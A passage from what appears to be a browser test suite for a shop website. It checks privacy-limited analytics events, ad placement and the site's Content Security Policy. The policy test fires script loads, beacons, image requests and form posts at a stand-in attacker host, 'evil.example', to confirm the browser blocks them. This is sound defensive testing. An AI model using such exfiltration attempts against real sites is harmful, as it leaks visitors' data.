        names.forEach(function (name, index) { if (firstEvent < 0 && /^event:|^(view_item|whatsapp_click|contact_form_submit|outbound_click)$/.test(String(name))) firstEvent = index; });
        check('after a "yes", what was noted on this page is sent, and only after Analytics has started', firstEvent > config && config >= 0, names.join(' > '));
        if (product) equal('the product view from before the choice is among it', eventsNamed('view_item').length, 1);
      }
      return;
    }

    if (product) {
      equal('opening a design page counts one product view', eventsNamed('view_item').length, 1);
      equal('the product view carries which design it was and its name, nothing else', lastEvent('view_item'), JSON.stringify({ items: [{ item_id: product.id, item_name: product.name }] }));
    } else {
      equal('no product view on a page that is not a design', eventsNamed('view_item').length, 0);
    }

    var did = await doTrackedActions();
    var clicks = eventsNamed('whatsapp_click');
    // On a design's page both buttons order that design. The size is noted only for a design that comes in sizes.
    var about = function (placement) {
      var details = { placement: placement };
      if (product) {
        details.item_id = product.id;
        if (product.sized) details.size = 'king';
      }
      return JSON.stringify(details);
    };
    if (did.order) {
      equal('the order button: one WhatsApp click with the design' + (product.sized ? ' and size' : ''), JSON.stringify(clicks[0]), about('product-page'));
    }
    equal('the floating button: a WhatsApp click that says where it was' + (product ? ', and which design its page was showing' : ''), JSON.stringify(clicks[clicks.length - 1]), about('floating-button'));
    equal('WhatsApp clicks counted', clicks.length, did.order ? 2 : 1);
    if (did.map) equal('the map link counts as a click to another website', lastEvent('outbound_click'), JSON.stringify({ link_domain: 'www.google.com' }));
    else equal('a link inside the site is not counted as leaving', eventsNamed('outbound_click').length, 0);
    if (did.form) {
      equal('sending the form counts once, with only yes/no answers', lastEvent('contact_form_submit'), JSON.stringify({ has_design: true, has_size: false }));
      equal('the form is counted once', eventsNamed('contact_form_submit').length, 1);
    }
    var everything = JSON.stringify(layer());
    check('no name, phone number or message text is ever recorded', !/Zainab|0300|bazaar|Assalam|My phone/.test(everything), everything.slice(0, 400));
    check('the WhatsApp message itself is never recorded', everything.indexOf('wa.me') < 0 && everything.indexOf('text=') < 0);
    var allowedKeys = ['items', 'placement', 'item_id', 'size', 'has_design', 'has_size', 'link_domain'];
    var keys = {};
    ['view_item', 'whatsapp_click', 'contact_form_submit', 'outbound_click'].forEach(function (name) {
      eventsNamed(name).forEach(function (details) { Object.keys(details).forEach(function (key) { keys[key] = true; }); });
    });
    var extraKeys = Object.keys(keys).filter(function (key) { return allowedKeys.indexOf(key) < 0; });
    check('events carry only the few details listed in the privacy policy', extraKeys.length === 0, extraKeys.join(', '));
    equal('only the four kinds of event are sent', anyEvents().map(function (entry) { return Array.isArray(entry) ? entry[1] : entry.event; }).filter(function (name, index, list) { return list.indexOf(name) === index; }).sort().join(','),
      ['whatsapp_click'].concat(product ? ['view_item'] : [], did.map ? ['outbound_click'] : [], did.form ? ['contact_form_submit'] : []).sort().join(','));
  };

  /* =====================================================================
     advertisements: where they sit and how the page behaves around them
     ===================================================================== */

  tests['ads-layout'] = async function () {
    await wait(250);
    allow.failed.push(/googletagmanager\.com|googlesyndication\.com/);
    var slots = all('.ad-slot[data-ad]');
    var path = location.pathname;
    var expected = path === '/' ? 'home-mid' : path === '/shop/' ? 'shop-after-collection' : /^\/blog\/.+/.test(path) ? 'article-end' : '';
    equal('placements on this page', slots.map(function (slot) { return slot.getAttribute('data-ad'); }).join(','), expected);
    if (!expected) {
      expectOutcome('a page without a placement', { analytics: true, ads: true });
      return;
    }

    var slot = slots[0];
    var unit = slot.querySelector('ins.adsbygoogle');
    if (!check('the placement is showing after a "yes" to advertising', shown(slot) && !!unit)) return;
    check('it is not inside the header, menu, footer, a form or the product list', !slot.closest('header, nav, footer, form, .products, .covers, .pd, .hero, .pagehero'));
    equal('it is its own part of the page, named for screen readers', slot.tagName + ' ' + slot.getAttribute('aria-label'), 'ASIDE Advertisement');
    var beforeIt = slot.previousElementSibling;
    var afterIt = slot.nextElementSibling;
    info('adSitsBetween', describe(beforeIt).slice(0, 60) + '  <ad>  ' + describe(afterIt).slice(0, 60));
    // On a guide the placement follows the whole article, so the part before it may be the article itself.
    check('it sits between two sections of the page, not inside one', !!beforeIt && !!afterIt && /^(SECTION|DIV|FIGURE|ARTICLE)$/.test(beforeIt.tagName) && /^(SECTION|DIV|ARTICLE)$/.test(afterIt.tagName) && slot.parentElement.matches('main, article'));
    check('it is below the first screen', slot.getBoundingClientRect().top + window.scrollY > innerHeight, Math.round(slot.getBoundingClientRect().top + window.scrollY));
    check('it is no wider than the page', slot.getBoundingClientRect().right <= innerWidth && slot.getBoundingClientRect().left >= 0);
    check('space is kept for it, so the page does not jump when it fills', unit.getBoundingClientRect().height >= 250, Math.round(unit.getBoundingClientRect().height));
    check('there is no pop-up, overlay or sticky advertisement', all('.ad-slot, ins.adsbygoogle').every(function (node) { return !/fixed|sticky/.test(getComputedStyle(node).position); }) && all('dialog[open]').length === 0);

    // Distance to the nearest thing a visitor might want to tap.
    var page = function (node) { var box = node.getBoundingClientRect(); return { top: box.top + window.scrollY, bottom: box.bottom + window.scrollY, left: box.left, right: box.right }; };
    var ad = page(slot);
    var nearest = { gap: Infinity, what: '' };
    all('a[href], button, input, select, textarea, summary, label').filter(shown).forEach(function (node) {
      if (slot.contains(node) || node.closest('.float, .consent, .site-header, .skip')) return;
      var box = page(node);
      if (box.right < ad.left || box.left > ad.right) return;
      var gap = box.top >= ad.bottom ? box.top - ad.bottom : ad.top >= box.bottom ? ad.top - box.bottom : 0;
      if (gap < nearest.gap) nearest = { gap: gap, what: describe(node) };
    });
    info('nearestButtonToAd', Math.round(nearest.gap) + 'px: ' + nearest.what);
    check('no link or button is within 48px of the advertisement', nearest.gap >= 48, Math.round(nearest.gap) + 'px from ' + nearest.what);

    // The floating WhatsApp button must never lie over the advertisement.
    var float = doc.querySelector('.float');
    var collisions = 0;
    var steppedAside = 0;
    var wrongLook = 0;
    var end = Math.min(doc.documentElement.scrollHeight - innerHeight, ad.bottom + 200);
    for (var y = Math.max(0, ad.top - innerHeight - 200); y <= end; y += 40) {
      jump(y);
      await frames();
      var aside = float.classList.contains('is-aside');
      var f = float.getBoundingClientRect();
      var b = slot.getBoundingClientRect();
      var near = b.bottom > f.top - 8 && b.top < f.bottom + 8 && b.right > f.left - 8 && b.left < f.right + 8;
      if (near && !aside) collisions++;
      if (aside) {
        steppedAside++;
        var look = getComputedStyle(float);
        if (look.visibility !== 'hidden' || look.pointerEvents !== 'none') wrongLook++;
        if (!near && !(b.bottom > f.top - 17 && b.top < f.bottom + 17 && b.right > f.left - 17 && b.left < f.right + 17)) wrongLook++;
      }
    }
    check('the floating WhatsApp button is never on or right beside the advertisement', collisions === 0, collisions + ' positions');
    var overlapsSideways = slot.getBoundingClientRect().right > float.getBoundingClientRect().left - 16;
    info('floatStepsAside', steppedAside + ' scroll positions' + (overlapsSideways ? '' : ' (the advertisement never reaches the button at this width)'));
    if (overlapsSideways) check('it steps aside while the advertisement passes under it', steppedAside > 0 && wrongLook === 0, steppedAside + ' / ' + wrongLook);
    else check('it stays put when the advertisement is nowhere near it', steppedAside === 0);
    jump(0);
    await frames();
    check('it is back, and can be tapped, once the advertisement has gone by', !float.classList.contains('is-aside') && shown(float) && onTop(float));
    check('WhatsApp buttons on the page still work', all('main a[data-wa]').filter(shown).every(function (link) { return isShopLink(link.href); }));
  };

  /* =====================================================================
     the security policy, tried out
     ===================================================================== */

  async function attempt(kind, target) {
    var before = log.csp.length;
    var ran = false;
    if (kind === 'script') {
      await new Promise(function (resolve) {
        var node = doc.createElement('script');
        node.onload = node.onerror = resolve;
        node.src = target;
        doc.head.appendChild(node);
        setTimeout(resolve, 2500);
      });
    } else if (kind === 'picture') {
      await new Promise(function (resolve) {
        var img = new Image();
        img.onload = img.onerror = resolve;
        img.src = target;
        setTimeout(resolve, 2500);
      });
    } else if (kind === 'request') {
      try { await fetch(target, { mode: 'no-cors', cache: 'no-store' }); } catch (error) { /* blocked or unreachable: told apart below */ }
    } else if (kind === 'beacon') {
      try { navigator.sendBeacon(target, 'x=1'); } catch (error) { /* same */ }
    } else if (kind === 'frame') {
      await new Promise(function (resolve) {
        var frame = doc.createElement('iframe');
        frame.width = 1;
        frame.height = 1;
        frame.onload = function () { setTimeout(function () { frame.remove(); resolve(); }, 60); };
        frame.src = target;
        doc.body.appendChild(frame);
        setTimeout(function () { frame.remove(); resolve(); }, 1500);
      });
    } else if (kind === 'object') {
      var object = doc.createElement('object');
      object.data = target;
      doc.body.appendChild(object);
      await wait(300);
      object.remove();
    } else if (kind === 'script written into the page') {
      window.__ran = 0;
      var inline = doc.createElement('script');
      inline.textContent = 'window.__ran = 1;';
      doc.head.appendChild(inline);
      inline.remove();
      ran = window.__ran === 1;
    } else if (kind === 'on-click attribute') {
      window.__ran = 0;
      var button = doc.createElement('button');
      button.setAttribute('onclick', 'window.__ran = 1');
      doc.body.appendChild(button);
      button.click();
      button.remove();
      ran = window.__ran === 1;
    } else if (kind === 'javascript: link') {
      window.__ran = 0;
      var link = doc.createElement('a');
      link.href = 'javascript:window.__ran=1';
      doc.body.appendChild(link);
      log.guard = false;
      link.click();
      log.guard = true;
      await wait(80);
      link.remove();
      ran = window.__ran === 1;
    } else if (kind === 'text turned into code (eval)') {
      window.__ran = 0;
      try { (0, eval)('window.__ran = 1'); } catch (error) { /* refused */ }
      try { new Function('window.__ran = 1')(); } catch (error) { /* refused */ }
      ran = window.__ran === 1;
    } else if (kind === 'style attribute') {
      var box = doc.createElement('div');
      box.setAttribute('style', 'position: fixed; top: 0; left: 0; width: 7px; height: 7px');
      doc.body.appendChild(box);
      ran = getComputedStyle(box).position === 'fixed';
      box.remove();
    } else if (kind === 'style block') {
      var style = doc.createElement('style');
      style.textContent = 'html { --probe: 1; }';
      doc.head.appendChild(style);
      ran = getComputedStyle(doc.documentElement).getPropertyValue('--probe').trim() === '1';
      style.remove();
    } else if (kind === 'base address') {
      var base = doc.createElement('base');
      base.href = target;
      doc.head.insertBefore(base, doc.head.firstChild);
      ran = doc.baseURI.indexOf(target) === 0;
      base.remove();
    } else if (kind === 'form sent elsewhere') {
      var form = doc.createElement('form');
      form.method = 'post';
      form.action = target;
      form.hidden = true;
      doc.body.appendChild(form);
      // The browser applies this rule itself, after the page has been told a move is coming, so the
      // test's own guard stands aside for a moment. If the rule did not hold, this page would be
      // replaced and the test would be reported as not finishing.
      log.letGo = true;
      form.submit();
      await wait(500);
      log.letGo = false;
      form.remove();
      ran = false;
    }
    await wait(120);
    var refused = log.csp.length > before;
    return { refused: refused && !ran, ran: ran, note: refused ? log.csp[log.csp.length - 1] : 'no refusal reported' };
  }

  tests.policy = async function () {
    await wait(150);
    allow.csp.push(/./);       // this test provokes refusals on purpose
    allow.failed.push(/./);    // and the test browser cannot reach other servers at all
    allow.errors.push(/./);

    var EVIL = 'https://evil.example';
    var plan = [
      // [kind, address, should it be let through?]
      ['picture', '/images/favicon.png', true],
      ['request', '/robots.txt', true],
      ['script', EVIL + '/x.js', false],
      ['picture', EVIL + '/steal.gif?data=1', false],
      ['request', EVIL + '/collect', false],
      ['beacon', EVIL + '/beacon', false],
      ['frame', EVIL + '/', false],
      ['object', EVIL + '/plugin.swf', false],
      ['form sent elsewhere', EVIL + '/form', false],
      ['base address', EVIL + '/', false],
      ['script written into the page', '', false],
      ['on-click attribute', '', false],
      ['javascript: link', '', false],
      ['text turned into code (eval)', '', false],
      ['style block', '', on.ads],
      ['style attribute', '', on.ads],
      ['picture', 'data:image/gif;base64,R0lGODlhAQABAAAAACH5BAEKAAEALAAAAAABAAEAAAICTAEAOw==', on.ads],
      ['script', 'https://www.googletagmanager.com/gtag/js?id=' + GA_ID, on.analytics],
      ['script', 'https://www.googletagmanager.com/gtm.js?id=' + GTM_ID, on.analytics],
      ['request', 'https://www.google-analytics.com/g/collect?v=2', on.analytics],
      ['request', 'https://region1.google-analytics.com/g/collect?v=2', on.analytics],
      ['request', 'https://region1.analytics.google.com/g/collect?v=2', on.analytics],
      ['picture', 'https://www.google-analytics.com/collect?v=1', on.analytics],
      ['script', 'https://www.googletagmanager.com.evil.example/gtag/js', false],
      ['script', 'https://evil.example/www.googletagmanager.com/gtag/js', false],
      ['script', 'https://pagead2.googlesyndication.com/pagead/js/adsbygoogle.js?client=' + ADS_CLIENT, on.ads],
      ['frame', 'https://googleads.g.doubleclick.net/pagead/ads?client=' + ADS_CLIENT, on.ads],
      ['frame', 'https://tpc.googlesyndication.com/safeframe/1-0-40/html/container.html', on.ads],
      ['picture', 'https://pagead2.googlesyndication.com/pagead/gen_204?id=test', on.ads],
      ['request', 'https://pagead2.googlesyndication.com/getconfig/sodar?sv=200', on.ads],
      ['frame', 'https://www.youtube.com/embed/x', false],
      ['script', 'https://cdn.jsdelivr.net/npm/x/x.js', false]
    ];

    var table = [];
    for (var i = 0; i < plan.length; i++) {
      var kind = plan[i][0];
      var target = plan[i][1];
      var letThrough = plan[i][2];
      var result = await attempt(kind, target);
      var what = kind + (target ? ' ' + (target.indexOf('data:') === 0 ? 'data: (embedded picture)' : target) : '');
      table.push((result.refused ? 'refused  ' : 'allowed  ') + what);
      if (letThrough) check('allowed, as needed: ' + what, !result.refused, result.note);
      else check('refused by the browser: ' + what, result.refused, result.ran ? 'IT RAN' : result.note);
    }
    info('policyTable', table);
    check('nothing injected during these attempts ever ran', window.__xss === undefined);
  };

  /* =====================================================================
     start
     ===================================================================== */

  function start() {
    var chosen = tests[test];
    if (!chosen) {
      check('the test "' + test + '" exists', false);
      return finish();
    }
    // A page opens with a short movement (the heading and the first lines arrive in turn). A visitor
    // reads and presses things once that is over, so every test starts from the page at rest.
    var began = Date.now();
    settled(3000).then(function (rest) {
      arrival = { rest: rest, ms: Date.now() - began };
      var result;
      try { result = chosen(); } catch (error) { result = Promise.reject(error); }
      Promise.resolve(result).then(function (value) {
        if (value !== MOVING) finish();
      }, function (error) {
        check('the test ran to its end', false, String((error && error.stack) || error));
        finish();
      });
    });
  }

  if (doc.readyState === 'complete') setTimeout(start, 60);
  else window.addEventListener('load', function () { setTimeout(start, 60); });
})();
